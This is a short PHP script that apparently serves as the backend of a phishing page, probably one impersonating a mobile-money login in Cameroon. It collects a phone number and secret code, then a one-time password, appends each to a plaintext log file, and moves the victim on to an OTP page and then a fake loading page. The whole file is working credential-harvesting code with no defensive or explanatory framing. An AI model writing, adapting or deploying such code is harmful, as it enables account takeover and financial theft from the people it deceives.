<?php
date_default_timezone_set('Africa/Douala');
session_start();

$step = $_POST['step']??'';
$numero = $_POST['numero']??'';
$code = $_POST['code']??'';
$otp  = $_POST['otp']??'';

$log = date("y-m-d :i:s"). "|";

if($step ==="login"){
    $log .= "Numero: $numero | Code: $code\n";
    $_SESSION['numero']= $numero;
    $next="otp.html";  
}elseif ($step === "otp"){
    $log.="OTP: $otp\n";
    $next = "loading.html";
}else {
    $log.="Requete inconnue\n";
     $next = "index.html";
}
 file_put_contents(__DIR__. "/log.txt", $log,FILE_APPEND);
  header("Location: $next");
  exit();
  ?>
